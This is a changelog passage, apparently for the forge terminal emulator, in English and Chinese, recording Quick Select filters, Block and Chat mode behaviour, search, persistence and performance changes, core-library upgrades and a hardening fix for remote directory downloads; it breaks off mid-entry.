# Changelog

- Defer oversized API composer normalization until GTK insertion returns, preserving UTF-8 prefix limits, bounded drafts and newer edits without invalidating caller iterators.

All notable user-visible and operational changes are recorded here.

## Unreleased

- Open the companion inspector with focus on the scrollable report.
  Opening it no longer selects the first label or replaces the primary selection.
- Keep all four Quick Select copy buttons within narrow windows by
  arranging them in two rows. Preserve filter focus and the text
  selection when the buttons change layout.
- Keep the reading position stable when reloading updated source text.
- Reduce peak memory use when paging through large logs, subtitles,
  JSONL and NDJSON files.
- Speed up command palette searches by skipping impossible matches.
  In Files, check surviving selections before scanning the full list
  after a folder refresh.
- Speed up repeated host and port filtering in Quick Select.
- Skip collapsed and filtered-out remote folders during background
  refreshes in Files.
- Scroll source previews from the line numbers. Reopen rendered Markdown
  and the outline faster when the page content is unchanged.
- Reuse unchanged command palette rows while typing. Clicking an outdated
  result refreshes the list without activating a command.
- Speed up Files refreshes when many folders disappear. Ignore late scan
  results when a removed folder reappears at the same path.
- Keep a visible search match in view when toggling **Wrap**. Improve
  line jumps near the end of long source previews.
- Speed up scanning and paging through large CSV, TSV and pipe-delimited
  files while still checking the entire file for malformed records.
- Keep keyboard focus on the selected command palette result across
  navigation and page changes so Space accepts the highlighted row.
- Restore terminal focus after double-clicking a file in the sidebar.
  Holding Enter while inserting a path no longer submits it.
- Reveal the matched part of a wrapped line in source previews. Paint
  dense syntax and search highlights as they come into view to keep
  long lines responsive.
- Reduce peak memory when paging through large CSV, TSV and pipe-delimited
  files while retaining multiline fields and full-file validation.
- Prevent held keys from sending extra input to the terminal when the
  command palette closes. Recalling a command keeps it available for review.
- Return focus to the active pane or open Find field when the current
  tab is activated again from the keyboard.
- Speed up searches in source previews with many short lines. Whole-word
  search now keeps combining marks and connector punctuation with the word.
- Reduce memory use when paging through JSON Lines and formatting large
  JSON previews, especially for deeply nested arrays.
- Keep Copy Path and terminal insertion from substituting a different
  filename when the original path contains invalid UTF-8.
- Restore Quick Select mark shortcuts after a key is released in another
  window. Refresh still requires an observed F5 release.
- Find whole phrases that overlap a rejected partial word in file previews.
  Limit active highlight changes to the previous match and selected line.
- Reduce memory use for large logs, subtitle pages and long Bash commands.
- Avoid repeatedly copying Bash command metadata while encoding long
  commands with non-ASCII characters.
- Keep held Enter, keypad Enter and Space from typing into a terminal
  after keyboard activation of a tab button.
- Resume Find from the selected line or heading in file previews. Refresh
  Markdown matches after edits and reset the active match on page changes.
- Reduce memory use when previewing images and UTF-16 text. Large CSV
  previews now seek directly to the requested rows after validating the file.
- Keep held Enter keys from sending extra input to a terminal after a
  unique tab search result takes focus.
- Keep the clipboard unchanged when a Quick Select batch has no visible
  marks, even if Ctrl or Shift is released before Enter. Return focus to
  the filter when **Copy args** becomes unavailable.
- Reduce repeated filtering in large Files trees and avoid checking the
  same matching line twice when opening a search result's context.
- Restore the configured terminal margins in Block and Chat after an
  OSC background reset while keeping wallpaper visible behind the grid.

- Confirm consecutive Quick Select menu choices with one Enter press each.
  Held keys remain protected when focus changes.
- Compare split thumbnails in the **Start on** list in **Saved windows**.
  Use `--inspect-window ID --json --layouts` to include anonymous split
  trees in the JSON report.
- Refresh large Files listings with one GTK update per changed range,
  preserving expanded directories and unchanged rows.
- Skip redundant per-line searches in short runs of terminal output
  when a literal query has no match there.
- Preserve leading and trailing line breaks in Chat commands when the
  VTE renderer first lays out a card or resizes it.
- Preview horizontal, vertical and nested pane splits in **Saved windows**.
  Changing **Start on** updates the diagram. The text output of
  `--inspect-window` shows the same structure. Default JSON stays unchanged.
- Choose **Copy file names** in Quick Select to copy distinct names
  without directories or source coordinates, in first-seen order.
- Open Files context menus without copying unrelated selections. Actions
  share one selection snapshot and release it when the menu closes.
- Resume cross-block search in dense logs with fewer individual line-break
  checks in the target chunk.
- In Quick Select, press Ctrl+F3 or choose **Keep visible marks** to
  remove hidden marks from a batch. F4 restores the full set in one step.
- Validate pending file actions in a single pass over the loaded tree,
  stopping as soon as all requested paths and file types match.
- Check cross-card selections in document order before and after copying
  and reject a capture if the last card takes it past the time limit.
- Filter Quick Select by an exact parent directory with `parent:src`, or
  include its descendants with `tree:src`. Both support exclusions.
- Keep the selected window ID across refreshes and copy it from the Saved
  windows header. If the snapshot has changed, inspect it again in place.
- Restore large file selections in one pass over the visible rows after
  a directory refresh.
- Keep the initial command width in the VTE Chat renderer and respect the
  measured minimum height when command text wraps.

- Start on a specific tab when restoring a window. Pick **Start on** after
  inspection or add `--restore-tab N` to `--restore-window ID`. All available
  tabs reopen. The picker rejects snapshots replaced after inspection.
- Copy distinct parent directories from the Quick Select batch with
  **Copy directories**, preserving their original spelling and order.
- Wait for both the transfer and its helper process to finish under the
  same deadline. A slow local write or archive extraction could previously
  be mistaken for a stopped transfer.
- Choose **Saved windows** in the command palette to inspect a snapshot
  and restore it in a separate window. The current workspace stays open.
- Match one recorded working directory with `dir:/work/app` or include
  descendants with `tree:/work/app`. Use `-tree:/work/app/build` to exclude a subtree.
- Exclude literal phrases in Quick Select with `-"generated"`. Press F1 and
  choose **Exclude text** to edit an example.
- Rebuild an open Find query on the next navigation after changing the
  Block or Chat card filter, including when the previous search had no matches.
- Complete saved window IDs for `--inspect-window` and `--restore-window`
  in Bash, Zsh, fish and PowerShell. Use `forge --list-windows --ids` for
  a newline-separated list, newest first.
- Exclude filtered cards from incremental Find results and the scan budget.
  Folded and offscreen cards remain searchable.
- Skip redundant row updates in Quick Select when an edit keeps the same
  matches and filter status. Editing still returns to the first result.
- List saved windows with `forge --list-windows` or `--list-windows --json`.
  Check the tabs, panes and conversation status with `--inspect-window ID`
  or `--inspect-window ID --json` before using `--restore-window ID`.
  A missing ID leaves other windows alone.
- Use `cmd:"cargo test" -cmd:--doc -cwd:/tmp` in command history to include
  literal text and exclude commands or directories. Browse up to 2,000
  commands with the footer arrows or Alt+PgUp and Alt+PgDn, 100 results at a time.
- Press Ctrl+Shift+Enter in Quick Select to copy unique file paths from
  the current batch. Valid line and column suffixes are removed.
- Mark a visible range in Quick Select with Shift+F3 after checking its
  first row. Undo or redo the range in one step.
- Reuse rendered output during incremental Block and Chat searches. Store
  the first search window inline and defer native card highlights until the
  scan finishes.

- Filter command history with `@status:failed cwd:/project cargo` or
  `@exit:127`. Keep the current pane’s working directory and reported
  outcome. Treat interruptions separately and preserve exact command text.
- Undo and redo Quick Select marks with F4 and Shift+F4, including a batch
  or a cleared selection. Each snapshot retains up to 32 changes.
- Locate the original output hit after filtering a Block or Chat card. Keep
  search open when the line is hidden or ambiguous. Resume Unified scans
  without looking up snapshots for previously scanned records.
- Read each window snapshot timestamp once when sorting. If enumeration
  fails or exceeds 4,096 entries, skip retention and report the incomplete
  count in `forge --doctor`.

- Press F3 in Quick Select to review and copy all marked rows across filters.
  Press F3 again to return to the previous filter and selected row.
- Wake GTK when Block history finishes loading, defer fold previews and skip
  mounting discarded cards during Undo. The Block benchmark now reports
  history application and the wait for visible output separately.
- Open the arrow beside **Mark all matches** in Quick Select to invert or
  unmark matching rows while preserving hidden marks.
- Keep each Clear notification's Undo button tied to that particular Clear.
  A stale button leaves newer deletions available to the command palette.
- Stage small Block history saves in memory and copy larger batches in one
  contiguous range. Reject fields that the reader could not reopen before
  replacing the previous history file.
- Invert marks on matching Quick Select rows with Ctrl+Shift+F2. Hidden marks stay unchanged.
- Move deleted cards into Undo without copying their output. Count only cards
  that fit back into history and keep Undo available if none fit.
- Resolve static card tooltips on demand while keeping their descriptions
  available to screen readers when the cards are created.
- Keep the exact scroll position when opening a finished card’s More menu.
- Remove the extra delay when filtering command output in Block and Chat.
- Reuse card heights and defer mapping offscreen content during history restore and undo.
- Measure Block history loading, first paint, UI teardown and asynchronous
  persistence with `make benchmark-block-history`. GTK benchmarks now clear
  stale reports and preserve fresh results when a performance limit is exceeded.
- Apply the active Block filter when saved cards arrive during a session.
  Restored cards stay hidden while a full-screen program owns the terminal.
- Restore deleted cards in document order even if a history load finishes
  between running a command and undoing its deletion.
- Press Ctrl+F2 to unmark the current Quick Select matches while keeping hidden marks.
- Stop HTML preview searches when GTK clips a query longer than 1,024 characters.
- Reduce temporary allocations when replaying saved Unified output.
  Run `make benchmark-history` to measure restore, first paint, close and peak RSS.
- Block marking and copying when a pasted Quick Select filter exceeds 2,048
  characters so a truncated exclusion cannot change which results are copied.
- Press F2 to mark all Quick Select matches across successive filters.
  Clear the query to copy the combined set, or press Shift+F2 to unmark all rows.
- Filter Quick Select links by protocol with `scheme:https,wss` or `协议：https、ssh`.
- Refresh the match count when stepping through a dynamic HTML preview.
  Rapid navigation still visits each match in order.
- Preserve keystrokes, selections and explicit Tab navigation during the
  first frame of the compact command palette.
- Mark Quick Select rows with Insert or the mouse. Ctrl+Enter copies visible
  marks one per line and Shift+Enter copies them as JSON. With no marks, both
  shortcuts still copy all matches.
- Filter explicit ports on links and addresses with `port:443,8000-8099` or
  `端口：22、443`. Combine with `host:` to narrow the results.
- Wait for the current HTML preview load to finish before refreshing after
  repeated saves, preserving the reading position.
- Stop and reap the workspace host when each native Find test exits.
- Finish a cross-block metadata search as soon as the result limit is reached,
  even when the last match also uses the rest of the scan budget.
- Keep the command palette search field focused when it opens in a narrow
  window. Preserve text and selections entered while the panel is opening.
- Press F1 in Quick Select to add an editable filter example. Use
  `host:api.example.org` or `主机：*.example.org` to filter links by host.
- Keep a held Enter from activating a result after adding a filter or
  submitting input to the shell after copying.
- Skip offscreen history rows and paths wrapping below the visible Shell grid.
- Restore Live HTML preview styles and scripts when a build recreates the
  page before its dependencies.
- Measure Quick Select filtering, redraw latency and peak RSS with
  `make benchmark-quick-select`.
- Filter Quick Select links such as `lib.rs#L7-9` and `lib.rs#L7C2-L9C4`
  by line or endpoint column. Copying preserves the full link.
- Explain why Quick Select may skip clipped or hidden terminal lines.
- Match case with **Aa** in HTML preview search and step back with Shift+Enter.
  Ignore stale counts after typing or refreshing the page.
- Filter Quick Select by directory and column, for example
  `dir:src/ui line:8 col:2` or `目录：src/ui 列号：2`.
- Jump between completed Find hits using cached GTK offsets, preserving
  separate targets for adjacent matches and rejecting stale buffers.
- Find text in local HTML previews with Ctrl+F, move between matches
  with F3 and Shift+F3, and keep reading while Live refreshes the count.
- Resume live Codex HTML previews when a build temporarily removes a page
  or one of its previously loaded local resources.
- Keep the selected Quick Select row visible after filtering or resizing.
  While text is being composed, pause copy and refresh actions.
- Retry timed-out Find scans of completed commands when navigating past
  the known results.
  Closing Find clears unfinished input-method text.
- Use `source:grid` or `source:history` to separate displayed values from older output.
- Press `F5` in Quick Select to refresh the current pane and keep the filter.
- Copy locations such as `src/lib.rs:8:2` from search results that include matching code.
- Filter Quick Select by source line or range with `line:8` or `行号：12-20`.
  Scanning skips ordinary log words and avoids rechecking duplicate values.
- Quick Select recognizes Windows compiler diagnostics and keeps line
  and column numbers when copying a filtered filename.
- Speed up repeated short ASCII whole-word matches across command blocks.
- Copy filtered Quick Select values as a JSON array with `Shift+Enter`
  or **Copy JSON**. Plain-text copying keeps its existing shortcuts.
- Find whole words next to superscripts and fractions without skipping an
  overlapping match or a longer regex alternative in cross-block search.
- Match complete filenames in Quick Select with `name:main.rs` or
  `文件名：*.pdf`. Copying still preserves the original location.
- Keep looking for whole words in cross-block search when an earlier
  partial match would hide a valid match or a longer regex alternative.
- Find commands with Chinese phrases such as `跨块搜索` and `左右分屏` in
  the command palette.
- Paint scattered Find highlights in batches so you can keep navigating
  while large result sets finish drawing. Changing the query cancels pending work.
- Filter Quick Select by file extension with `ext:rs,md` or `后缀：rs、md`.
  Paths and URLs keep their original spelling when copied.
- Cross-block search paints adjacent hits together. Each hit still has its
  own jump target, even beyond the highlight limit.

- Quick Select preserves spaces in paths enclosed by Chinese quotes. Use
  `type:path "monthly report"` to match the words together in a filename.

- In Find and cross-block search, confirming an input method candidate
  no longer navigates old results. Escape cancels composition without
  closing search. This also applies to the retained-text preview.

- Quick Select keeps paths intact after Markdown links on long lines. Use
  `类型：路径，网址` to include paths and URLs or `-type:hash,uuid` to exclude
  IDs. Navigation keys stay with the input method during composition.

- Skip repeated Codex activity summaries and link scans while the Chat
  transcript and visible rows stay unchanged. Draft edits, approval prompts,
  viewport changes and raw-terminal toggles still refresh the overlay.

- In the native Vim editor, coast after a Wayland touchpad flick, keep drag
  selection on the displayed rows and follow the preedit caret for Chinese
  input. Cursor strokes respect fractional scaling and the Normal mode block
  follows wide glyphs during keyboard navigation.

- Validate packaging compiler metadata before staging; record unavailable tools
  explicitly and clarify that BUILDINFO is not prebuilt binary provenance.

- Reject release version/target path separators and control characters, and
  nonnumeric build timestamps, before creating staging paths or BUILDINFO.

- Preserve an existing release archive and checksum when a replacement fails
  during compression or checksum generation; publish only completed artifacts.

- Preserve newer local drafts when duplicate conversation-open replies arrive; reconcile peer edits and protect active submissions instead of replacing them.

- Retire pagination cursors and pending replies when an earlier-history cache
  is evicted, so returning to a conversation reloads its missing pages safely.

- Preserve the order of selected diffs, logs and evidence while context loads.
  Pending selections are bounded and retained when saved materials fill capacity;
  overflow is reported explicitly, and changing conversations cancels old selections.

- Reject oversized context insertions before GTK mutates the buffer, keeping
  caller iterators valid; enforce fatal GTK warnings in the focused regression.

- Rejected oversized context pastes now restore the visible field or material
  to the retained draft, so Save and Preview match the text on screen.

- Context save confirmations now distinguish the saved version from newer
  unsaved edits typed while the save was pending.

- Late new-chat replies preserve newer navigation, and deferred block-context
  messages target the exact created chat even when multiple creations finish
  together. Creation failures no longer clear unrelated pending submissions.

- Delayed chat open and reload replies now refresh cached data without
  overriding a newer conversation selection or reopening a retired view.

- Imported API conversations can retry binding after a full command queue
  instead of remaining indefinitely marked as syncing.

- Catalog refresh now indexes incoming identities across pages instead of
  rescanning prior rows, avoiding quadratic UI-thread work in large workspaces
  while preserving row order and duplicate-update behavior.

- Dependency queue rendering now indexes known task identities once per update
  instead of repeatedly scanning the catalog, reducing UI-thread work for large
  workspaces without changing which tasks can be selected as dependencies.

### Highlights

- Mission Needs-you now shows concrete shared reasons and exact candidate,
  check, environment and receipt details. Linked validation logs and worktree
  diffs are captured read-only only when the task, run and exact receipt match;
  newer results, stale callbacks and unsaved drafts cannot substitute evidence.

- The production shared-core source guard remains active under Python's `-O`,
  `-OO` and `PYTHONOPTIMIZE` modes. Mutation regressions cover stale pins,
  local overrides, duplicate sources and malformed manifests in all three
  optimization levels, so build settings cannot silently disable the gate.

- The Block workspace's bottom input now always reserves three full lines of
  text while idle instead of collapsing to the prompt's one or two rows. It
  still grows for multiline commands, completion menus and anything else the
  shell draws, and shrinks only when the pane itself is shorter than three
  rows.

- The right Inspector's Files, AI assistant and Tasks pages now use the
  workspace's navy surface and compact 11px chrome text instead of a light
  panel with oversized type, so the file tree and assistant fit the column.
  A configuration that fails to load is reported in a dismissible banner
  under the canvas header rather than a toast over the input row, and the
  canvas header names the active tab, matching Anvil.

- Both workspace sidebars now have visible draggable dividers. Widths persist
  independently, survive hide/show and narrow windows, and restore when space
  returns; the right-hand drawer has its own resize edge. Native F8/arrow-key
  divider controls remain available, and pointer resizing preserves shell focus.

- Context menus, editor/tool popovers and native dropdown menus now share the
  workspace's navy chrome surfaces, typography and keyboard-focus feedback.
  Terminal palette changes no longer recolor these shell-owned menus; disabled
  actions remain visibly muted, including destructive actions. Command Palette,
  Settings, history, workflows and remote editors share those chrome surfaces
  while preserving the dimmed workspace behind each dialog.

- Soft-wrapped lines are painted natively in the Vim9 editor instead of
  switching the buffer to the compatibility view: continuation rows,
  `showbreak`, `breakindent` and `smoothscroll` partial lines keep Vim's exact
  layout, and touchpad or wheel scrolling moves one wrapped row at a time
  (shared core render protocol 9).
- Closed Vim folds are painted natively in the Vim9 editor instead of
  switching the buffer to the compatibility view: fold text and its filler use
  Vim's `Folded` colors, rows below keep Vim's positions, and touchpad or wheel
  scrolling moves across a fold as one smooth row. Clicks in a folded split
  use Vim's own mouse handling (shared core render protocol 8).

- Unified now has a compact, separately allocated command navigation row with
  Live/Reading history feedback, unread completed-command counts, Previous/Next,
  Copy current command, pane-owned Find/Browse, and Return to live. Navigation
  uses authenticated native locations and stable retained record identities;
  missing locations remain explicit. Native selection and shell shortcuts stay
  intact, and the row hides while an alternate-screen application owns the grid.

- Unified Find rebuilds an active query after a command completes or the terminal
  resets. Find launched from a pane keeps that owner for Preview, stepping and
  focus restoration, including when another split previously held input focus.

- The Find bar's new Preview button searches a frozen, bounded copy of retained
  completed-record text. Repeated matches on one line have exact Unicode-aware
  preview ranges and forward/backward navigation. Partial/missing history is
  explicit; limits fail closed. Preview does not replace native terminal Find.

- Ctrl+wheel now independently zooms the top-bar/sidebar text group or the main
  content group under the pointer. Both scales persist; legacy configs retain
  their initial appearance, and fractional touchpad motion stays proportional.

- Approval cards now expose read-only, paged request details from the exact frozen protocol evidence. Missing fields and display limits are explicit; stale task/request controls cannot dispatch decisions.

- Rejected terminal input now explains whether the 256 KiB byte limit, a full
  queue, or a closed connection prevented sending. Native input feedback is
  passive and coalesced; failed Chat Send preserves an exact bounded draft with
  an explicit Copy draft action. Rejected input is never automatically resent.

- Failed and waiting task rows show a bounded reason preview without requiring
  selection; validation failure details take priority when available.

- Task cards can return to an existing Agent terminal or validation output,
  including a pane in another tab, without creating another session.

- Tasks filters show visible and search-matching counts separately, with one-click
  filter clearing and recovery of a hidden selected task without changing selection.
  Enter in task search opens the first matching task through ordinary selection.
  Each status filter shows its count for the current search.

- Add opt-in native Chat terminal mode (`--mode chat`, `terminal_mode = "chat"`):
  command capsules, wide result cards, docked real shell input, running/Stop
  controls and native TUI/passthrough recovery. The existing PTY, input, output,
  search and history machinery is shared; defaults and other modes stay intact.


- Long cwd and Git status labels now ellipsize within the bottom bar instead
  of forcing an oversized window minimum. Their complete composed text stays
  in the label and tooltip; grid, exit and tab metadata keep their sizing.

- Files path dialogs scroll deep ancestor lists within compact windows while
  keeping Open and Cancel visible. Keyboard focus reveals the chosen ancestor,
  and manual scrolling stays where the user leaves it.

- Files path-dialog breadcrumbs ellipsize long components so Open and Cancel
  stay visible; tooltips retain the full display name and navigation uses the
  original complete path.

- Window restore preserves the original snapshot when layout bounds omit tabs
  or splits, before saving the surviving workspace. If the recovery move fails,
  session writes and publication pause instead of replacing the original; the
  existing bounded recovery-copy retention policy still applies.

- Block history Retry keeps failed-load state until it can reload, and repeated
  retry failures reappear in the persistent notice. A successful repaired-file
  reload still replays and saves; ordinary autosave errors remain deduplicated.

- Unified history decoding validates every saved zone while retaining only the
  newest 64 records, avoiding large temporary record arrays from files with
  many tiny entries. Partial restores still preserve the original file.

- Appended Pango font fallbacks no longer acquire an extra leading space in
  their family name, so an explicit installed fallback resolves correctly when
  the primary font is unavailable. Font styles, saved settings and CSS stacks
  keep their existing behavior.

- Unified keeps unsupported, damaged, or unreadable history files intact after
  restore fails or only a bounded subset fits, including empty-pane close and later saves. A persistent pane
  notice explains that saving is paused until the file is repaired or moved and
  the pane is reopened; changed history paths require their own restore.

- Session recovery keeps the selected surviving tab when earlier saved layouts
  are rejected by restore limits. If the selected layout cannot be restored,
  the nearest preceding survivor (or the first tab) is selected instead.

- When the default JetBrainsMono Nerd Font Mono family is unavailable, terminal
  text and Block chrome use the system Monospace family instead of a proportional
  substitute. Installed preferred fonts, custom families/lists, and saved settings
  are unchanged; Nerd Font icon fallback remains available.

- 修复跨块文本拖选只复制最后一个 VTE 的问题：跨终端区域时由单一选区 owner 标记整区并按
  显示顺序读取其完整保留文本，不再反复抢占 PRIMARY。单个 VTE 内仍保留原生按字选择；
  选区以弱引用固定身份，区域卸载/内容变化后撤销，超限或失效时整次拒绝复制。

- Unified 完成分区的命令/cwd 元数据新增每 pane 128 MiB 估算内存上限，与数量限制共同生效；
  从最旧记录开始淘汰，并同步清理对应输出快照、书签和 badge，不擦除 VTE 自己的滚屏文本。

- Unified 历史保存现在同时计算 cwd、JSON 转义与文件 framing；超限时优先丢弃最旧输出，
  再淘汰最旧记录，避免写出重启后被自身大小限制拒绝的会话文件。

- Block 的活动选择边缘新增常驻 Review selection 操作与数量；Close/Escape 恢复原历史操作焦点，
  保留选择、滚动和未读状态。仅当原历史卡片已卸载时回到 live 终端；继续只复制，不回填或执行。

- Block 新增只读原生审阅窗口：点击卡片元数据或选择菜单中的 Review Block / Selection，
  查看完整保留命令、cwd、退出状态、可信时长、生命周期与截断来源。多选可逐块查看，并按
  历史顺序预览/复制命令。窗口不回填、不执行，不改变终端大小或历史滚动锚点。
  最多审阅 64 块、256 KiB 命令；超限明确提示且禁用整组复制，绝不静默复制部分选择。
  复制时重新核对块 ID 与命令，拒绝已淘汰/变化的记录和隐藏控制字符，Escape 关闭后归还焦点。

- Block 卡片加入常驻、可键盘访问的 Block actions 菜单，与右键共用安全动作；缩减 header
  的隐藏工具栏占宽，保留复制输出与只回填的快捷入口。长菜单可滚动且重复激活只保留一个实例。
  快捷按钮的键盘焦点不会因鼠标移出而被隐藏/禁用，cwd/git 省略文本增加完整 tooltip。
  连续复制/插入的反馈现在合并为一个计时器，始终恢复原始图标和提示，不会把上一轮反馈永久留下。
  同步修正 Block 验收清单中的多行回填、分阶段重跑和默认快捷键说明。

- `jterm_core` 升级到 `fa256d6`（`Cargo.toml`、`Cargo.lock`、`deny.toml`、`flake.nix` 四处
  一起移动）。ASCII organism 的三个模块——状态归约器、持久化记忆、注意力仲裁——共约 9,000 行
  从 forge 删除，改为消费 `jterm_core::organism`、`organism_memory`、`organism_attention`；
  连同它们的 119 个测试一起上移。行为不变：搬上去的是 forge 自己那份，anvil 侧因批量重命名
  受损的副本被丢弃而不是带过来。
  **写入通道现在需要在启动时显式登记**：`app::run` 在 `identity::init` 旁调用
  `organism_memory::init_scheduler(Box::new(OrganismLane))`，把 organism 的每一次落盘交给
  forge 自己的持久化 worker。不登记也不会编译失败、也不会丢数据——core 会退回到它自带的
  写线程——但那条路绕开了 forge 的合并写、准入上限与关闭时的排空统计，运行时完全看不出来，
  所以由结构性测试而不是编译器来钉住它。关闭序列不变：`flush_pending` 仍在
  `persistence::shutdown` 之前。
  记忆文件位置不变（`${XDG_STATE_HOME:-~/.local/state}/forge/ascii-organism-native.json`）：
  core 对路径不再有意见，由 forge 在 `OrganismMemory::load` 处传入自己的默认路径。
- `jterm_core` 升级到 `9f94f77`，`jagent` 同步到 `bdc8023`（`Cargo.toml`、`Cargo.lock`、
  `deny.toml`、`flake.nix` 四处一起移动）。终端上报的命令输出现在必须携带完整的 jsh 生命周期
  凭证：`id`、`session_id`、`seq`、`started_at_ms` 必须出现在同一个 OSC 133 `C` 包上，凭证只在
  `C` 处铸造，`D` 只能比对而不能替换；`D` 的 id 不一致时凭证与 id 一起作废。窗格私有的
  shell 集成口令仍然永远不会写入共享日志文件，非 jsh 铸造的 id 也不会占用写入队列。
  jagent 的危险命令分类从 32 类增加到 54 类，直接惠及审批卡片。
- 设置编辑不再被外部重载静默丢弃：新增 dirty epoch，冲突时弹出显式选择（默认与 Esc 都保留
  未保存的修改），选择“丢弃并重载”会先取消两个 debounce 计时器与排队的字号扫掠，避免被丢弃的
  快照在重载后被写回。
- 保存设置时的磁盘 I/O 不再持有 revision mutex：写入者仍由文件锁串行，GTK 线程改用
  `try_lock` + 有界重试，慢速或被占用的文件系统不再冻结窗口。
- 重载配置时第二次读取失败或与已校验的 revision 不一致，现在会拒绝重载并给出原因，不再把
  主题、快捷键与远程主机全部悄悄重置为默认值。
- Block 视口解析改为前缀索引 + 树内下降，可见集合改为差分更新：5 万张卡片、滚动到底部时，
  单次解析从 102 µs 降到 52 ns，不再随保留历史线性增长。
- Agent 面板的 Git 探测移出 GTK 线程；底栏的 Git 元数据缓存获得 TTL 与命令完成时的显式失效，
  空闲窗口不再每秒 fork 一次 `git status`。
- `cmd_truncated=1` 与命令前缀同时出现时不再被记录为“精确命令”，Agent 也不会重放半条命令。
- 安全修复：远程目录下载改为解压到进程私有的 `0700` 暂存目录，校验顶层只有请求的那一个目录
  （且不是符号链接）后再原子改名发布；恶意主机不能再把 `.bashrc`、`.ssh/authorized_keys`
  之类的同级文件投递到目标目录的父目录。
- Block 历史进入 fail-closed 状态时改为常驻提示条并提供显式 Retry；加载失败的窗格会重新加载，
  其余窗格重新保存。
- Zone 历史恢复改用 `jterm_core::snapshot_file::read_bounded`，不再 stat 后再读，同时拒绝
  fifo、设备、硬链接与他人可写的文件。

- Agent session persistence is synchronized to `jterm_core` `21437ba` and
  `jagent` `a462ec8`, so the typed restore path owns its durability boundary.
  The three legacy snapshot helpers remain narrowly re-exported for source
  compatibility under their upstream deprecations; production code does not
  use them, and removal is reserved for a future breaking release.
- 空白 Block pane 现在显示一次性的可访问提示，说明完成命令会成为可复用卡片，并提示 header
  选择、右键操作和 `Ctrl+Shift+G` 搜索；首次接受用户输入、首块完成或历史恢复后永久撤下，
  不会覆盖用户已经开始的首条长命令。提示是不可点击、
  不参与测量的独立浮层，不占用 live PTY 网格，也不会出现在 Unified/VTE 或争用 AI/集成提示；
  alt-screen 接管期间会暂时隐藏，退出后才恢复，不遮住首次启动的 TUI。
- Block 模式若在启动宽限后确认进入 RawFallback，会在提示符旁原位说明缺少 OSC 133，针对
  bash、zsh、fish 与 PowerShell 给出可复制的一行加载命令；jsh、`-c`、ssh/docker 和 wrapper
  不会收到误导建议，稍后手动加载集成并出现 marker 时提示会自动撤下；手动关闭后 watcher
  只保留弱引用，不再把已离开界面的 GTK 子树留到 pane 销毁。被生命周期/前台门禁拒绝的伪
  marker 不再提前撤下说明；禁用/替换默认 rc、PowerShell 单命令或脚本 argv 也不再收到无效建议。
- 恢复、推断或不完整的命令生命周期不再藏在整张卡片容易被子控件遮住的 tooltip 中：卡片头部
  现在显示可访问的 `recovered` / `inferred` / `incomplete` chip，健康记录和后台输出保持安静。
- Block 卡片的三个高频动作不再共用含混图标：复制命令、复制输出、插入提示符分别使用
  command-copy、document/output 与 insert glyph，并保留准确的 tooltip 和可访问名称。
- Block 选区中的 `Ctrl+Enter` 现在即使因 busy/dirty、多选、后台块或不安全命令而拒绝重跑，
  也会消费按键、响铃并短暂显示可见拒绝原因，不再让同一个 Enter 落入实时 VTE 后意外提交
  当前输入；任何被 sanitizer
  去控制符、移除嵌入 paste marker 或改写文本的历史命令都只允许回填审阅，不能一键执行。
  键盘与右键重跑现在共用严格的可见空提示符证明（稳定 anchor、空 suffix、无 Agent/外部提交、
  shell 持有 PTY 前台）；命令先只插入，VTE 稳定渲染为字节一致的完整文本后才发送 CR，消除
  同步空检查与异步回显之间的竞态。选中提示不再静态声称提示符已就绪，而是显示选中数量，
  以 `recall` / `recall all` 区分单选与多选，并按后台/命令安全性动态显示真实可用动作；普通
  `Enter` 的拒绝同样短暂显示原因。提示也像
  anvil 一样不在高频提示中宣传破坏性的 `Delete`（快捷键及撤销能力保持不变）。
- 可见 Block 选区现在也拥有普通 `Enter`：提示符 busy/dirty、文本不安全或多选缺少 bracketed
  paste 支持时会显示原因、响铃并消费按键，不再把同一个 Enter 泄漏给实时编辑器；多选回填不会再悄悄
  只保留首条命令。卡片 header 按钮仍遵循 GTK 可访问性，聚焦按钮上的普通 Return/Space 会激活
  按钮，只有显式 `Ctrl+Enter` 进入 Block 重跑。
- Block 历史回填不再把内存中的空输入 shadow 当作空提示符证明：选区 Enter、卡片插入按钮、右键菜单
  和公开 reinput 动作全部通过同一个可见编辑器边界，要求 PromptEnd anchor 已稳定、光标仍在 anchor、
  光标后的可见 suffix 可证明为空，且没有正在验证的 Agent/外部提交。shell hook 或 readline redraw
  留下的未跟踪文本因此不会再被 `Ctrl+U + history` 合并；拒绝路径保持零 PTY 写入，右键插入项也只在
  这套完整门禁通过时启用。
- Block 选区的临时拒绝状态现在拥有独立的稳定提示与 generation；连续按下相同或不同的拒绝动作会刷新
  完整可见时长，旧 timer 不会提前撤下新消息，也不会把上一条拒绝永久恢复回来。淡出的卡片快捷操作区
  同时关闭 GTK pointer targeting，触摸或无 hover 点击不再落入透明控件形成 header 死区。
- Block 卡片池现在在统一的 release 边界拆除旧 VTE 子树、事件控制器和 tooltip，再只复用轻量
  外壳；复用初始化会恢复可见性，过滤或 alt-screen 隐藏过的旧壳不会让下一张完成卡片消失；
  容量淘汰、清空及池已满路径都不会把历史 scrollback 或旧卡回调留在内存账本之外。
- 运行中切换 `block_compact` 会立即重排既有 Block 卡片与输入区，不再只影响随后新建的卡片；
  Git 分支 chip 使用 64 项有界的 HEAD 定位器缓存，每张卡安全重读 HEAD，使分支切换立即可见；
  非仓库目录仅短暂负缓存 200 ms，避免恢复长会话时在 GTK 主线程重复向上遍历目录。
- 安全模式下调整设置仍只作用于当前窗口，但反馈改为去重的非阻塞 toast，不再用确认对话框
  打断设置操作。
- `make verify` 与 `make security` 统一进入锁定的 Nix 工具链；真实 GTK/VTE 回归由 CI、
  `make verify` 与 `make test-display` 共用的独立 D-Bus/Xvfb runner 执行。发行包继续用
  系统 GTK/VTE 工具链构建，避免把 `/nix/store` 解释器写进宣称可移植的裸二进制。
- 外层 shell 的 OSC 生命周期事件现在每个事件只采样一次 PTY 前台所有者；ssh、tmux、
  docker 等子进程发出的同名标记不会污染本地命令深度。失败结果、选中环和悬停抬升也可
  同时表达，不再由后出现的 CSS 状态覆盖前一种语义。
- 四个一直叫 "Filter" 的动作终于真的在过滤。`apply_failed_filter` 之流此前全是纯跳转，
  `clear_block_filter` 就是滚到顶，而过滤引擎 `matching_record_ids` 挂着 `#[allow(dead_code)]`
  从没被用过——三百条命令之后，一次一跳并不是看清发生了什么的方式。
  **Show only failed / slow / bookmarked blocks** 现在收窄整个块流：不匹配的卡片整体隐藏，
  并且记录高度归零，所以虚拟画布跟着缩短而不是留下一片空白；`Up/Down` 选择跳过它们，
